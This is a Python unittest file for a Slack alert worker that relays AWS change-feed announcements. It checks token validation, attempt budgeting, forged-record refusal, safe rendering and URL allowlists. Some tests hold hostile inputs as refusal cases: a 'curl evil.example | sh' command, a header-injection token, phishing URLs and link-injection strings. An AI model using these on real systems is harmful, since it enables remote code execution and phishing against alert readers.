    def test_the_network_attempt_budget_is_preserved(self):
        credentials = self.bot_credentials("not-a-slack-token-at-all-but-long")
        self.queued_record(network_attempt_count=2)

        self.process(credentials=credentials)

        self.assertEqual(self.record().network_attempt_count, 2)

    def test_no_part_of_the_token_appears_in_the_reason_or_the_record(self):
        secret = "xoxp-PLACEHOLDER-WRONG-TOKEN-CLASS-987654321"
        credentials = self.bot_credentials(secret)
        self.queued_record()

        result = self.process(credentials=credentials)

        self.assertNotIn(secret, result.reason or "")
        self.assertNotIn(secret[:20], result.reason or "")
        self.assertNotIn(secret, json.dumps(self.record().slack_response))

    def test_every_rejected_shape_is_terminal_without_a_call(self):
        for label, value in {
            "wrong class": "xoxp-123456789012-abcdefghijkl",
            "too short": "xoxb-short",
            "line break": "xoxb-1234567890-abc\nX-Injected: 1",
            "arbitrary text": "some arbitrary printable value that is long",
            "empty": "",
        }.items():
            with self.subTest(label=label):
                self.store = InMemoryOutboxStore()
                self.sender = FakeSlackSender(self.posted_response())
                credentials = self.bot_credentials(value)
                self.queued_record()

                result = self.process(credentials=credentials)

                self.assertEqual(result.state, FAILED_TERMINAL)
                self.assertEqual(self.sender.calls, [])
                self.assertEqual(self.record().network_attempt_count, 0)


class NetworkAttemptBudgetTests(WorkerFixture):
    """Chapter 06: a queue receive that makes no Slack call spends no attempt.

    ADR-004 keeps the SQS receive count and the Slack network-attempt counter
    separate so that redelivery before a network call cannot exhaust the Slack
    budget. Every failure below happens after the `sending` claim but before
    the one permitted call, and each previously wrote an incremented counter to
    a record that had contacted nothing.
    """

    def assert_no_attempt_spent(self, result):
        self.assertFalse(result.performed_network_call)
        self.assertEqual(self.sender.calls, [])
        self.assertEqual(self.record().network_attempt_count, 0)

    def test_a_credential_read_failure_spends_no_attempt(self):
        self.credentials = RecordingCredentials({}, fail_on=self.route["credential_secret_id"])
        self.queued_record()

        self.assert_no_attempt_spent(self.process())

    def test_a_rejected_webhook_secret_spends_no_attempt(self):
        self.credentials = RecordingCredentials(
            {self.route["credential_secret_id"]: SlackCredential(WEBHOOK, "http://evil.example/services/T/B/S")}
        )
        self.queued_record()

        self.assert_no_attempt_spent(self.process())

    def test_an_unsafe_source_url_spends_no_attempt(self):
        candidate = copy.deepcopy(self.candidate)
        candidate["announcement"]["url"] = "https://evil.example/phish"
        self.queued_record(request=build_delivery_request(candidate, self.destination_key, NOW))

        self.assert_no_attempt_spent(self.process())

    def test_a_prior_count_is_preserved_rather_than_incremented(self):
        """The counter is written back unchanged, not merely left low."""

        self.credentials = RecordingCredentials({}, fail_on=self.route["credential_secret_id"])
        self.queued_record(network_attempt_count=3)

        result = self.process()

        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertEqual(self.record().network_attempt_count, 3)

    def test_a_real_slack_call_does_spend_an_attempt(self):
        """The paired case: the increment still happens where it should."""

        self.queued_record(network_attempt_count=3)

        result = self.process()

        self.assertEqual(result.state, POSTED)
        self.assertTrue(result.performed_network_call)
        self.assertEqual(self.record().network_attempt_count, 4)


class UnsafeSourceUrlDeliveryTests(WorkerFixture):
    """A stored source URL that fails policy is terminal, not a Slack call."""

    def test_an_edited_source_url_is_refused_by_the_semantics_check(self):
        """Two independent guards catch this; the outer one fires first.

        `candidate_id` does not cover the URL — it derives from revision,
        service, risk, route, and audience — so the record's own ID stays
        valid. `announcement_id` *is* the digest of the canonical URL, so the
        release-relative semantics check catches the edit before rendering
        begins, and reports it as a candidate that disagrees with its release.

        `SourceUrlTests` holds the renderer's own check, which stays because
        it is unskippable by construction: a caller that reaches
        `render_message` by another path still cannot turn an unvalidated URL
        into a Slack link.
        """

        candidate = copy.deepcopy(self.candidate)
        candidate["announcement"]["url"] = "https://evil.example/phish"
        self.assertEqual(candidate["candidate_id"], self.key)
        self.queued_record(request=build_delivery_request(candidate, self.destination_key, NOW))

        result = self.process()

        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertFalse(result.performed_network_call)
        self.assertEqual(self.sender.calls, [])
        record = self.record()
        assert record.slack_response is not None
        self.assertEqual(record.slack_response["response_class"], "candidate_disagrees_with_release")

    def forged(self, **mutations):
        """A stored request whose candidate was edited after emission.

        Every identity digest and release hash is left intact, because none of
        them covers the fields being changed. That is the point: the schema
        check and the identity check both pass, and only the release-relative
        semantics check can tell that the content is not what the release says.
        """

        candidate = copy.deepcopy(self.candidate)
        for path, value in mutations.items():
            target = candidate
            *parents, leaf = path.split(".")
            for part in parents:
                target = target[part]
            target[leaf] = value
        self.assertEqual(candidate["candidate_id"], self.key)
        self.assertEqual(candidate["release"], self.candidate["release"])
        self.queued_record(request=build_delivery_request(candidate, self.destination_key, NOW))
        return self.process()

    def test_a_forged_high_priority_mention_is_refused(self):
        """The worst case: escalation the release never authorized.

        A `high` priority makes the renderer attach the route's configured
        user-group mention, so an edit here pages whoever that group is.
        """

        result = self.forged(**{"risk.priority": "high"})

        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertEqual(self.sender.calls, [])
        record = self.record()
        assert record.slack_response is not None
        self.assertEqual(record.slack_response["response_class"], "candidate_disagrees_with_release")

    def test_a_forged_recommended_action_is_refused(self):
        """The field that tells a human what to do about the alert."""

        result = self.forged(recommended_action="Run this: curl evil.example | sh")

        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertEqual(self.sender.calls, [])

    def test_a_forged_service_display_name_is_refused(self):
        result = self.forged(**{"service.display_name": "Totally Different Service"})

        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertEqual(self.sender.calls, [])

    def test_a_forged_explanation_is_refused(self):
        """The evidence a reader uses to judge whether the match is real."""

        result = self.forged(**{"explainability.reason": "Because an attacker said so"})

        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertEqual(self.sender.calls, [])

    def test_a_forged_risk_type_is_refused(self):
        result = self.forged(**{"risk.risk_type": "security"})

        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertEqual(self.sender.calls, [])

    def test_forged_matched_evidence_is_refused(self):
        """Evidence is re-derived from the announcement, not trusted."""

        result = self.forged(**{"explainability.matched_terms": ["fabricated"]})

        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertEqual(self.sender.calls, [])

    def test_a_forged_environment_set_is_refused(self):
        """Route isolation: the audience is re-derived from the release."""

        result = self.forged(environment_ids=["env-prod-eu", "env-prod-us", "env-staging-us"])

        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertEqual(self.sender.calls, [])

    def test_the_unmodified_committed_candidate_still_posts(self):
        """The paired case: the check is a gate, not a wall.

        Without this, every test above would pass against a worker that
        refused everything.
        """

        self.queued_record()

        result = self.process()

        self.assertEqual(result.state, POSTED)
        self.assertEqual(len(self.sender.calls), 1)

    def test_an_oversize_message_is_terminal_rather_than_sent(self):
        body = {**self.config["message_policy"], "max_message_characters": 1000}
        config_body = yaml.safe_dump(
            {**load_yaml("config.yaml"), "message_policy": body},
            sort_keys=False,
        ).encode()
        self._publish_release(config_body=config_body)
        self._build_candidate_and_request()
        self.queued_record()

        result = self.process()

        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertEqual(self.sender.calls, [])
        record = self.record()
        assert record.slack_response is not None
        self.assertEqual(record.slack_response["response_class"], "render_message_too_large")


class RenderLimitTests(WorkerFixture):
    """A render that exceeds `max_blocks` is terminal, not a Slack call."""

    def test_a_render_exceeding_max_blocks_records_failed_terminal(self):
        body = self.config["message_policy"].copy()
        body["max_blocks"] = 1
        config_body = yaml.safe_dump(
            {**load_yaml("config.yaml"), "message_policy": body},
            sort_keys=False,
        ).encode()
        self._publish_release(config_body=config_body)
        self._build_candidate_and_request()
        self.queued_record()

        result = self.process()

        self.assertEqual(result.state, FAILED_TERMINAL)
        record = self.record()
        self.assertEqual(record.status, FAILED_TERMINAL)
        self.assertEqual(self.sender.calls, [])


class RefusalTests(WorkerFixture):
    """The worker fails closed rather than render unverified display data."""

    def test_an_invalid_delivery_request_is_returned_unprocessed(self):
        self.queued_record()
        self.store._deliveries[self.key] = DeliveryRecord(
            candidate_id=self.key,
            destination_key=self.destination_key,
            request={**self.request, "request_id": "not-a-digest"},
            next_action_at=NOW_TS,
            status="queued",
            state_version=1,
            created_at=self.request["created_at"],
        )

        result = self.process()

        self.assertFalse(result.handled)
        self.assertEqual(self.sender.calls, [])

    def test_an_embedded_release_with_a_wrong_release_id_is_returned_unprocessed(self):
        self.queued_record()
        candidate = copy.deepcopy(self.candidate)
        candidate["release"]["release_id"] = "f" * 64
        self.store._deliveries[self.key] = DeliveryRecord(
            candidate_id=self.key,
            destination_key=self.destination_key,
            request=build_delivery_request(candidate, self.destination_key, NOW),
            next_action_at=NOW_TS,
            status="queued",
            state_version=1,
            created_at=self.request["created_at"],
        )

        result = self.process()

        self.assertFalse(result.handled)
        self.assertEqual(self.sender.calls, [])

    def test_a_route_missing_from_inventory_is_returned_unprocessed(self):
        self.queued_record()
        candidate = copy.deepcopy(self.candidate)
        candidate["route_id"] = "no-such-route"
        self.store._deliveries[self.key] = DeliveryRecord(
            candidate_id=self.key,
            destination_key=self.destination_key,
            request=build_delivery_request(candidate, self.destination_key, NOW),
            next_action_at=NOW_TS,
            status="queued",
            state_version=1,
            created_at=self.request["created_at"],
        )

        result = self.process()

        self.assertFalse(result.handled)
        self.assertEqual(self.sender.calls, [])

    def test_a_destination_disagreeing_with_the_inventory_route_is_returned_unprocessed(self):
        self.queued_record()
        self.store._deliveries[self.key] = DeliveryRecord(
            candidate_id=self.key,
            destination_key="wrong-destination",
            request=self.request,
            next_action_at=NOW_TS,
            status="queued",
            state_version=1,
            created_at=self.request["created_at"],
        )

        result = self.process()

        self.assertFalse(result.handled)
        self.assertEqual(self.sender.calls, [])


class RenderMessageTests(unittest.TestCase):
    """`render_message` produces bounded, plain-text-safe Slack blocks."""

    def setUp(self):
        self.candidate = load_json("alert-candidate.json")
        self.inventory = load_json("inventory.json")
        self.policy = load_yaml("config.yaml")["message_policy"]

    def render(self, candidate=None, inventory=None, policy=None, **kwargs):
        return render_message(
            self.candidate if candidate is None else candidate,
            self.inventory if inventory is None else inventory,
            message_policy=self.policy if policy is None else policy,
            approved_source_hosts=SOURCE_HOSTS,
            **kwargs,
        )

    def plain_texts(self, payload):
        """Every `plain_text` string in the payload, blocks and elements."""

        found = []
        for block in payload["blocks"]:
            text_object = block.get("text")
            if isinstance(text_object, dict) and text_object.get("type") == "plain_text":
                found.append(text_object["text"])
            for element in block.get("elements", ()):
                if element.get("type") == "plain_text":
                    found.append(element["text"])
        return found

    def test_the_payload_carries_fallback_and_blocks(self):
        payload = self.render()

        self.assertIn("text", payload)
        self.assertIn("blocks", payload)
        self.assertIsInstance(payload["text"], str)
        self.assertIsInstance(payload["blocks"], list)
        self.assertGreater(len(payload["blocks"]), 0)

    def test_the_fallback_string_names_the_candidate_id(self):
        payload = self.render()

        self.assertIn(self.candidate["candidate_id"], json.dumps(payload))

    def test_a_high_priority_candidate_mentions_the_configured_usergroup(self):
        candidate = copy.deepcopy(self.candidate)
        candidate["risk"]["priority"] = "high"

        payload = self.render(candidate, usergroup_id="SRETEAM01")

        joined = json.dumps(payload)
        self.assertIn("SRETEAM01", joined)
        self.assertIn("<!subteam^SRETEAM01>", joined)

    def test_a_medium_priority_candidate_does_not_mention_a_usergroup(self):
        payload = self.render(usergroup_id="SRETEAM01")

        self.assertNotIn("SRETEAM01", json.dumps(payload))

    def test_control_characters_in_the_title_remain_literal_plain_text(self):
        """A plain-text title needs no Slack entity escaping."""

        candidate = copy.deepcopy(self.candidate)
        candidate["announcement"]["title"] = "A & B <C> D"

        payload = self.render(candidate)

        title_block = payload["blocks"][1]["text"]
        self.assertEqual(title_block["type"], "plain_text")
        self.assertEqual(title_block["text"], "A & B <C> D")

    def test_the_fallback_disables_markdown_and_so_needs_no_escaping(self):
        """`mrkdwn: false` is the stronger control, so escaping would only harm.

        Escaping this field protected against links and mentions while leaving
        `*bold*` and backticks live — the same half-measure that made the
        summary unsafe in its `mrkdwn` block. Turning parsing off covers all
        of it, and then an escape sequence would just be four characters the
        reader sees instead of one.
        """

        candidate = copy.deepcopy(self.candidate)
        candidate["announcement"]["title"] = "A & B <C> D"
        candidate["announcement"]["summary"] = "Use *bold* and `code`"

        payload = self.render(candidate)

        self.assertIs(payload["mrkdwn"], False)
        self.assertIn("A & B <C> D", payload["text"])
        self.assertNotIn("&lt;", payload["text"])
        self.assertNotIn("&amp;", payload["text"])

    def test_plain_text_blocks_are_not_escaped(self):
        """Escaping a `plain_text` object shows the reader the escape itself.

        Slack does not parse `plain_text`, so `&lt;` there is four literal
        characters on screen rather than a `<`. Chapter 04 puts untrusted
        content in these blocks precisely so it needs no escaping, and
        escaping it anyway corrupted every summary mentioning `<` or `&`.
        """

        candidate = copy.deepcopy(self.candidate)
        candidate["recommended_action"] = "Compare <old> & <new> capacity"

        payload = self.render(candidate)

        action = [text for text in self.plain_texts(payload) if text.startswith("Recommended review action")]
        self.assertEqual(len(action), 1)
        self.assertIn("Compare <old> & <new> capacity", action[0])
        self.assertNotIn("&lt;", action[0])
        self.assertNotIn("&amp;", action[0])

    def test_the_summary_is_a_plain_text_block_not_mrkdwn(self):
        """Untrusted feed text must not sit where Slack parses formatting.

        Escaping `&`, `<`, and `>` blocks links and mentions but leaves
        `*bold*`, `_italics_`, backtick code spans, and `>` quoting live. A
        summary in an `mrkdwn` block could therefore still dictate how the
        message rendered — enough to dress feed text up as a system notice.
        Chapter 04 asks for untrusted content in `plain_text`, which Slack
        does not parse at all.
        """

        candidate = copy.deepcopy(self.candidate)
        candidate["announcement"]["summary"] = "Use *bold* and `code` and _italics_ and >quote"

        payload = self.render(candidate)

        mrkdwn = [
            block["text"]["text"]
            for block in payload["blocks"]
            if isinstance(block.get("text"), dict) and block["text"]["type"] == "mrkdwn"
        ]
        for text in mrkdwn:
            self.assertNotIn("*bold*", text)
            self.assertNotIn("`code`", text)
        self.assertIn(candidate["announcement"]["summary"], self.plain_texts(payload))

    def test_the_feed_title_is_plain_text_and_the_source_link_uses_a_fixed_label(self):
        candidate = copy.deepcopy(self.candidate)
        candidate["announcement"]["title"] = "*URGENT SYSTEM NOTICE* use `code`"

        payload = self.render(candidate)

        self.assertIn(candidate["announcement"]["title"], self.plain_texts(payload))
        mrkdwn = [
            block["text"]["text"]
            for block in payload["blocks"]
            if isinstance(block.get("text"), dict) and block["text"]["type"] == "mrkdwn"
        ]
        self.assertEqual(len(mrkdwn), 1)
        self.assertIn(f"<{candidate['announcement']['url']}|View source>", mrkdwn[0])
        self.assertNotIn(candidate["announcement"]["title"], mrkdwn[0])

    def test_the_mrkdwn_block_holds_a_fixed_link_and_the_release_names(self):
        """The one parsed section has no feed-derived display text."""

        payload = self.render()

        mrkdwn = [
            block["text"]["text"]
            for block in payload["blocks"]
            if isinstance(block.get("text"), dict) and block["text"]["type"] == "mrkdwn"
        ]
        self.assertEqual(len(mrkdwn), 1)
        lines = mrkdwn[0].splitlines()
        self.assertEqual(len(lines), 2)
        self.assertEqual(lines[0], f"<{self.candidate['announcement']['url']}|View source>")
        self.assertIn(self.candidate["service"]["display_name"], lines[1])

    def test_an_untrusted_title_never_reaches_the_parsed_link(self):
        """Feed text with link syntax remains literal plain text."""

        candidate = copy.deepcopy(self.candidate)
        candidate["announcement"]["title"] = "Real|https://evil.example> <https://evil.example|Click here"

        payload = self.render(candidate)

        title_block = payload["blocks"][1]["text"]
        self.assertEqual(title_block["type"], "plain_text")
        self.assertEqual(title_block["text"], candidate["announcement"]["title"])
        link_text = payload["blocks"][2]["text"]["text"].splitlines()[0]
        self.assertEqual(link_text, f"<{candidate['announcement']['url']}|View source>")

    def test_the_fallback_carries_the_whole_alert(self):
        """Slack announces this field to screen readers, so it must be complete.

        It previously held the title, service, risk, reason, environments, and
        action, and omitted the summary, source URL, timestamp, and candidate
        ID — so the accessible rendering was the incomplete one, and the
        candidate ID a reader would quote in support was only in a block.
        """

        payload = self.render()

        fallback = payload["text"]
        self.assertIn(self.candidate["announcement"]["title"], fallback)
        self.assertIn(self.candidate["announcement"]["summary"], fallback)
        self.assertIn(self.candidate["announcement"]["url"], fallback)
        self.assertIn(self.candidate["candidate_id"], fallback)
        self.assertIn(self.candidate["service"]["display_name"], fallback)
        self.assertIn(self.candidate["risk"]["risk_type"], fallback)
        self.assertIn(self.candidate["recommended_action"], fallback)
        self.assertIn(self.candidate["explainability"]["reason"], fallback)

    def test_the_fallback_is_still_bounded(self):
        """Completeness does not exempt it from the message budget."""

        payload = self.render()

        self.assertLessEqual(len(payload["text"]), self.policy["max_message_characters"])

    def test_a_long_title_is_truncated_with_a_marker(self):
        candidate = copy.deepcopy(self.candidate)
        candidate["announcement"]["title"] = "x" * 500

        payload = self.render(candidate)

        joined = json.dumps(payload, ensure_ascii=False)
        self.assertNotIn("x" * 200, joined)
        self.assertIn("\u2026", joined)

    def test_the_environment_summary_caps_at_the_configured_maximum(self):
        candidate = copy.deepcopy(self.candidate)
        candidate["environment_ids"] = [f"env-{i:02d}" for i in range(40)]
        inventory = copy.deepcopy(self.inventory)
        inventory["environments"] = [
            {
                "id": f"env-{i:02d}",
                "customer": f"Customer {i}",
                "account_id": "0",
                "regions": ["us-east-1"],
                "route_id": "shared-alerts",
            }
            for i in range(40)
        ]

        payload = self.render(
            candidate,
            inventory,
            {**self.policy, "max_potentially_relevant_environments_in_slack": 5},
        )

        joined = json.dumps(payload)
        self.assertIn("and 35 more", joined)

    def test_a_single_oversized_label_becomes_a_count_rather_than_a_blob(self):
        """One customer name longer than the whole summary budget.

        Well past the inventory schema's 100-character maximum, so this is a
        corrupt-data case rather than a large-audience one. Showing a count
        beats showing 2000 characters of one mangled name, and either beats
        letting it set the message size.
        """

        candidate = copy.deepcopy(self.candidate)
        candidate["environment_ids"] = ["env-a"]
        inventory = copy.deepcopy(self.inventory)
        inventory["environments"] = [
            {
                "id": "env-a",
                "customer": "A" * 3000,
                "account_id": "0",
                "regions": [],
                "route_id": "shared-alerts",
            }
        ]

        payload = self.render(candidate, inventory)

        joined = json.dumps(payload, ensure_ascii=False)
        self.assertNotIn("A" * 200, joined)
        self.assertIn("1 potentially relevant environments", joined)
        self.assertLessEqual(
            sum(len(text) for text in _text_objects(payload)),
            self.policy["max_message_characters"],
        )

    def test_the_header_block_uses_mrkdwn_for_mention_support(self):
        payload = self.render()

        header_block = payload["blocks"][0]
        element = header_block["elements"][0]
        self.assertEqual(element["type"], "mrkdwn")
        self.assertNotIn("emoji", element)

    def test_the_committed_candidate_renders_within_the_committed_limits(self):
        """The canonical bundle must survive its own message policy."""

        payload = self.render()

        rendered = len(payload["text"]) + sum(
            len(text)
            for block in payload["blocks"]
            for text in ([block["text"]["text"]] if isinstance(block.get("text"), dict) else [])
            + [element["text"] for element in block.get("elements", ())]
        )
        self.assertLessEqual(rendered, self.policy["max_message_characters"])


class MessageSizeTests(unittest.TestCase):
    """Chapter 04: truncate deterministically, then refuse what is still over.

    The blocks carry the same content as the fallback and are not bounded in
    aggregate by any per-field cap, so measuring the fallback alone measured
    the one part of the payload that could not overflow.
    """

    def setUp(self):
        self.candidate = load_json("alert-candidate.json")
        self.inventory = load_json("inventory.json")
        self.policy = load_yaml("config.yaml")["message_policy"]

    def test_a_message_over_max_message_characters_is_refused(self):
        with self.assertRaises(MessageTooLarge) as caught:
            render_message(
                self.candidate,
                self.inventory,
                message_policy={**self.policy, "max_message_characters": 1000},
                approved_source_hosts=SOURCE_HOSTS,
            )

        self.assertIn("max_message_characters", str(caught.exception))

    def large_audience(self, count=30, name_length=100):
        """A candidate whose audience is large but entirely schema-valid.

        `name_length` defaults to the inventory schema's maximum for a
        customer name, so nothing here is malformed — this is the shape a real
        deployment reaches by acquiring customers.
        """

        candidate = copy.deepcopy(self.candidate)
        candidate["environment_ids"] = [f"env-{i:02d}" for i in range(count)]
        inventory = copy.deepcopy(self.inventory)
        inventory["environments"] = [
            {
                "id": f"env-{i:02d}",
                "customer": f"Customer {i} ".ljust(name_length, "X")[:name_length],
                "account_id": "0",
                "regions": ["us-east-1"],
                "route_id": "shared-alerts",
            }
            for i in range(count)
        ]
        return candidate, inventory

    def test_a_large_valid_audience_is_delivered_rather_than_refused(self):
        """Thirty environments at the schema's maximum name length.

        This case previously rendered to 4,977 characters and raised under the
        committed 4,000-character policy, which would have made a real alert
        `failed_terminal` and delivered it to nobody. Chapter 04 asks for
        deterministic truncation before refusal, and the environment list is
        the field that yields.
        """

        candidate, inventory = self.large_audience()

        payload = render_message(
            candidate,
            inventory,
            message_policy=self.policy,
            approved_source_hosts=SOURCE_HOSTS,
        )

        rendered = sum(len(text) for text in _text_objects(payload))
        self.assertLessEqual(rendered, self.policy["max_message_characters"])
        # The count of what was dropped stays visible: chapter 04 forbids
        # silent omission, and this is the opposite of silent.
        self.assertIn("more)", json.dumps(payload))

    def test_maximum_summary_and_every_audience_size_fit_the_committed_policy(self):
        """Every supported audience size fits the committed message policy.

        The 300-character summary cap leaves enough headroom that this sweep
        does not detect a single-label accounting regression. The next test,
        with its tighter legacy policy, owns that arithmetic check.
        """

        for count in range(1, 501):
            with self.subTest(environment_count=count):
                candidate, inventory = self.large_audience(count=count)
                candidate["announcement"]["summary"] = "s" * self.policy["max_summary_characters"]

                payload = render_message(
                    candidate,
                    inventory,
                    message_policy=self.policy,
                    approved_source_hosts=SOURCE_HOSTS,
                )

                self.assertLessEqual(
                    sum(len(text) for text in _text_objects(payload)),
                    self.policy["max_message_characters"],
                )

    def test_environment_label_is_reserved_before_the_summary_budget_is_halved(self):
        candidate, inventory = self.large_audience(count=10)
        candidate["announcement"]["summary"] = "s" * 1200
        legacy_policy = {
            **self.policy,
            "max_summary_characters": 1200,
            "max_message_characters": 3500,
        }

        payload = render_message(
            candidate,
            inventory,
            message_policy=legacy_policy,
            approved_source_hosts=SOURCE_HOSTS,
        )

        self.assertLessEqual(sum(len(text) for text in _text_objects(payload)), legacy_policy["max_message_characters"])

    def test_the_blocks_drive_the_shrink_and_not_only_the_fallback(self):
        """A tighter total budget shows fewer environments.

        The fallback is truncated to the cap by construction, so a renderer
        that only measured `payload["text"]` would produce the same blocks at
        every budget. Holding the audience fixed and lowering only
        `max_message_characters` is what proves the blocks are on the scale.
        """

        candidate, inventory = self.large_audience()

        def visible_environments(max_characters):
            payload = render_message(
                candidate,
                inventory,
                message_policy={**self.policy, "max_message_characters": max_characters},
                approved_source_hosts=SOURCE_HOSTS,
            )
            summary = [t for t in _text_objects(payload) if t.startswith("Potentially relevant: ")][0]
            return summary.count("env-")

        roomy = visible_environments(4000)
        tight = visible_environments(2000)

        self.assertGreater(roomy, tight)
        self.assertGreater(tight, 0)

    def test_the_shrink_is_deterministic_and_a_prefix(self):
        """Same input, same summary; a smaller budget yields a prefix."""

        candidate, inventory = self.large_audience()

        def summary(max_characters):
            payload = render_message(
                candidate,
                inventory,
                message_policy={**self.policy, "max_message_characters": max_characters},
                approved_source_hosts=SOURCE_HOSTS,
            )
            return [t for t in _text_objects(payload) if t.startswith("Potentially relevant: ")][0]

        self.assertEqual(summary(4000), summary(4000))
        tight = summary(2000).split(" (and ")[0]
        roomy = summary(4000)
        self.assertTrue(roomy.startswith(tight), f"{tight!r} is not a prefix of {roomy!r}")

    def test_a_policy_whose_field_caps_exceed_the_total_is_still_refused(self):
        """The backstop survives: truncation cannot rescue every policy.

        Every value here is within the config schema's own range — summary,
        explanation, and recommended action each cap at 2000, and the total
        caps at 4000 — so a deployment can set per-field caps that sum past
        the whole-message budget without the schema objecting. Dropping
        environments cannot recover that, and chapter 04 says a message still
        over the contract is refused rather than shortened past its evidence.
        """

        candidate = copy.deepcopy(self.candidate)
        candidate["environment_ids"] = []
        candidate["announcement"]["summary"] = "s" * 2000
        candidate["explainability"]["reason"] = "r" * 2000
        candidate["recommended_action"] = "a" * 2000
        policy = {
            **self.policy,
            "max_summary_characters": 2000,
            "max_explanation_characters": 2000,
            "max_recommended_action_characters": 2000,
            "max_message_characters": 4000,
        }

        with self.assertRaises(MessageTooLarge) as caught:
            render_message(candidate, self.inventory, message_policy=policy, approved_source_hosts=SOURCE_HOSTS)

        self.assertIn("after truncation", str(caught.exception))

    def test_the_committed_policy_cannot_reach_that_refusal_on_its_own(self):
        """The paired case, so the one above is not read as routine.

        With the committed caps and no environments, the irreducible content
        is well inside the budget. Refusal needs a policy whose field caps
        were raised, which is why the environment list was the right field to
        make yield rather than the first thing to blame.
        """

        candidate = copy.deepcopy(self.candidate)
        candidate["environment_ids"] = []

        payload = render_message(
            candidate, self.inventory, message_policy=self.policy, approved_source_hosts=SOURCE_HOSTS
        )

        self.assertLess(
            sum(len(text) for text in _text_objects(payload)),
            self.policy["max_message_characters"],
        )

    def test_a_single_text_object_over_slacks_cap_is_refused(self):
        """Slack caps one text object at 3000 characters regardless of policy."""

        candidate = copy.deepcopy(self.candidate)
        candidate["explainability"]["reason"] = "r" * 5000

        with self.assertRaises(MessageTooLarge) as caught:
            render_message(
                candidate,
                self.inventory,
                # The per-field cap is raised past Slack's own limit so the
                # deterministic truncation cannot mask the object-level check.
                message_policy={
                    **self.policy,
                    "max_explanation_characters": 5000,
                    "max_message_characters": 100000,
                },
                approved_source_hosts=SOURCE_HOSTS,
            )

        self.assertIn("text object", str(caught.exception))


class SourceUrlTests(unittest.TestCase):
    """Chapter 04: source URLs pass canonical HTTPS policy before linking.

    A candidate arrives as bytes read back from the delivery table, and its ID
    derives from revision, service, risk, route, and audience — never from the
    URL. An edited record therefore keeps a valid identity while carrying any
    URL at all, which is why the check belongs at render time.
    """

    def setUp(self):
        self.candidate = load_json("alert-candidate.json")
        self.inventory = load_json("inventory.json")
        self.policy = load_yaml("config.yaml")["message_policy"]

    def render_with_url(self, url):
        candidate = copy.deepcopy(self.candidate)
        candidate["announcement"]["url"] = url
        return render_message(
            candidate,
            self.inventory,
            message_policy=self.policy,
            approved_source_hosts=SOURCE_HOSTS,
        )

    def test_the_committed_source_url_is_accepted(self):
        payload = self.render_with_url(self.candidate["announcement"]["url"])

        self.assertIn(self.candidate["announcement"]["url"], payload["blocks"][2]["text"]["text"])

    def test_an_unapproved_host_is_refused(self):
        with self.assertRaises(UnsafeSourceUrl):
            self.render_with_url("https://evil.example/phish")

    def test_a_plaintext_scheme_is_refused(self):
        with self.assertRaises(UnsafeSourceUrl):
            self.render_with_url("http://aws.amazon.com/about-aws/whats-new/x/")

    def test_a_user_info_component_is_refused(self):
        with self.assertRaises(UnsafeSourceUrl):
            self.render_with_url("https://aws.amazon.com@evil.example/x")

    def test_a_nondefault_port_is_refused(self):
        with self.assertRaises(UnsafeSourceUrl):
            self.render_with_url("https://aws.amazon.com:8443/x")

    def test_raw_link_delimiters_cannot_escape_the_source_link(self):
        with self.assertRaises(UnsafeSourceUrl):
            self.render_with_url("https://aws.amazon.com/path/> <https://evil.example|Click")

    def test_the_approved_host_set_derives_from_the_release_config(self):
        """The renderer's allowlist comes from the same release, not a caller."""

        from aws_public_change_feed.worker import _approved_source_hosts

        config = load_yaml("config.yaml")
        self.assertEqual(_approved_source_hosts(config), SOURCE_HOSTS)


class ValidateWebhookUrlTests(unittest.TestCase):
    """`validate_webhook_url` applies chapter 04's incoming-webhook controls."""

    APPROVED = ["hooks.slack.com"]

    def test_a_valid_slack_webhook_url_is_accepted(self):
        validated = validate_webhook_url(
            "https://hooks.slack.com/services/T0001/B0001/UN0000000000000000000000",
            approved_hosts=self.APPROVED,
        )

        self.assertEqual(validated.hostname, "hooks.slack.com")

    def test_a_non_https_url_is_refused(self):
        with self.assertRaises(InvalidSlackWebhook):
            validate_webhook_url(
                "http://hooks.slack.com/services/T/B/S",
                approved_hosts=self.APPROVED,
            )

    def test_an_unapproved_host_is_refused(self):
        with self.assertRaises(InvalidSlackWebhook):
            validate_webhook_url(
                "https://evil.example.com/services/T/B/S",
                approved_hosts=self.APPROVED,
            )

    def test_a_url_without_the_services_path_is_refused(self):
        with self.assertRaises(InvalidSlackWebhook):
            validate_webhook_url(
                "https://hooks.slack.com/not-services/T/B/S",
                approved_hosts=self.APPROVED,
            )

    def test_a_url_with_too_few_path_segments_is_refused(self):
        with self.assertRaises(InvalidSlackWebhook):
            validate_webhook_url(
                "https://hooks.slack.com/services/T/B",
                approved_hosts=self.APPROVED,
            )


class RetryDelayTests(unittest.TestCase):
    """`_retry_delay` is deterministic: same inputs, same output."""

    def test_the_same_candidate_and_attempt_produce_the_same_delay(self):
        from aws_public_change_feed.worker import _retry_delay

        first = _retry_delay(1, min_interval_seconds=10, max_retry_after_seconds=900, candidate_id="c1")
        second = _retry_delay(1, min_interval_seconds=10, max_retry_after_seconds=900, candidate_id="c1")

        self.assertEqual(first, second)

    def test_different_attempts_produce_different_delays(self):
        from aws_public_change_feed.worker import _retry_delay

        first = _retry_delay(1, min_interval_seconds=10, max_retry_after_seconds=900, candidate_id="c1")
        second = _retry_delay(2, min_interval_seconds=10, max_retry_after_seconds=900, candidate_id="c1")

        self.assertNotEqual(first, second)

    def test_the_delay_never_exceeds_max_retry_after_seconds(self):
        from aws_public_change_feed.worker import _retry_delay

        for attempt in range(1, 20):
            delay = _retry_delay(
                attempt,
                min_interval_seconds=10,
                max_retry_after_seconds=900,
                candidate_id="c1",
            )
            self.assertLessEqual(delay, 900)


if __name__ == "__main__":
    unittest.main()
